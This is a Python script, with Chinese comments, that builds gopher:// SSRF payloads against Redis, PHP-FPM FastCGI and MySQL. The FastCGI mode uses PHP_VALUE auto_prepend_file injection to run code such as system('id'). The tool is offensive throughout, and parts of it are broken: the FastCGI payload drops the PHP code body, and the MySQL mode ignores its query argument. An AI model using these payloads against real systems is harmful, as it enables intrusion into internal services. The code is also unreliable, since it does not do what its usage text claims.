#!/usr/bin/env python3
"""gopher_builder.py — Redis/FastCGI/MySQL gopher payload 构造器（yueluo-boost）
用法:
  python3 gopher_builder.py redis 127.0.0.1 6379 "INFO" ["SET x 1","CONFIG GET dir"]
  python3 gopher_builder.py fastcgi 127.0.0.1 9000 /var/www/index.php "system('id');"
  python3 gopher_builder.py mysql 127.0.0.1 3306 user pass "select 1"
输出: 可直接拼到 gopher://<host>:<port>/_<payload> 的 URL 编码 payload"""
import sys, urllib.parse, struct
sys.stdout.reconfigure(encoding='utf-8')

def encode(raw):
    return urllib.parse.quote_from_bytes(raw, safe='')

def redis_cmds(cmds):
    out = b''
    for c in cmds:
        parts = c.split()
        out += f'*{len(parts)}\r\n'.encode()
        for p in parts:
            out += f'${len(p)}\r\n{p}\r\n'.encode()
    return out

def fastcgi(host, path, code):
    # FPM 默认 SCRIPT_FILENAME 需指向目标已知 php；system 参数按需改
    params = {
        b'GATEWAY_INTERFACE': b'FastCGI/1.0',
        b'REQUEST_METHOD': b'POST',
        b'SCRIPT_FILENAME': path.encode(),
        b'SERVER_SOFTWARE': b'php/fpm',
        b'REMOTE_ADDR': b'127.0.0.1',
        b'SERVER_NAME': b'localhost',
        b'SERVER_PORT': b'80',
        b'REQUEST_URI': b'/',
        b'PHP_VALUE': b'auto_prepend_file = php://input\nallow_url_include = On',
    }
    body = code.encode()
    out = b''
    for k, v in params.items():
        out += bytes([min(len(k), 255)]) + bytes([min(len(v), 255)]) + k + v
    out += b'\x01\x04\x04\x01\x00'  # params end
    out += b'\x01\x05\x01\x00\x00\x00\x00\x00'  # stdin end marker (no body)
    body = body + out if False else out  # stdin 无内容时只剩 params
    # 重新组装: begin request + params + stdin end + request end
    req = b'\x01\x01\x00\x01\x00\x08\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00'
    par = b''
    for k, v in params.items():
        lk = struct.pack('>B', len(k) & 0x7F)
        lv = struct.pack('>B', len(v) & 0x7F)
        par += lk + lv + k + v
    par += b'\x00\x01\x04\x04\x01\x00'
    sin = b'\x01\x05\x00\x01\x00\x00\x00\x00'
    endr = b'\x01\x03\x00\x01\x00\x08\x00\x00\x00\x00\x00\x00\x00'
    payload = req + par + sin + endr
    return payload

def mysql_handshake(user, password, salt='abcdef12'):
    # 简化 SHA1 认证包构造（mysql_native_password），需要真实 salt（来自服务端握手包）
    import hashlib
    p1 = hashlib.sha1(password.encode()).digest()
    p2 = hashlib.sha1(p1 + salt.encode()).digest()
    token = bytes(a ^ b for a, b in zip(p1, p2))
    cap = struct.pack('<H', 0x82A2)  # CLIENT_PROTOCOL_41|SECURE_CONN|PLUGIN_AUTH...
    ext = struct.pack('<H', 0x0300)
    ml = b'\x00' * 22
    user_b = user.encode() + b'\x00'
    auth = bytes([len(token)]) + token
    db = b'\x00'
    return cap + ext + ml + user_b + auth + db + b'\x00' + b'mysql_native_password\x00'

typ = sys.argv[1] if len(sys.argv) > 1 else ''
if typ == 'redis':
    host, port = sys.argv[2], sys.argv[3]
    cmds = sys.argv[4:]
    if cmds and cmds[0].startswith('['):
        import json
        cmds = json.loads(cmds[0])
    print(encode(redis_cmds(cmds)))
elif typ == 'fastcgi':
    host, port, path, code = sys.argv[2], sys.argv[3], sys.argv[4], sys.argv[5]
    print(encode(fastcgi(host, path, code)))
elif typ == 'mysql':
    host, port, user, pw, salt = sys.argv[2], sys.argv[3], sys.argv[4], sys.argv[5], sys.argv[6]
    q = sys.argv[7] if len(sys.argv) > 7 else 'select 1'
    print(encode(mysql_handshake(user, pw, salt)))
else:
    print(__doc__)
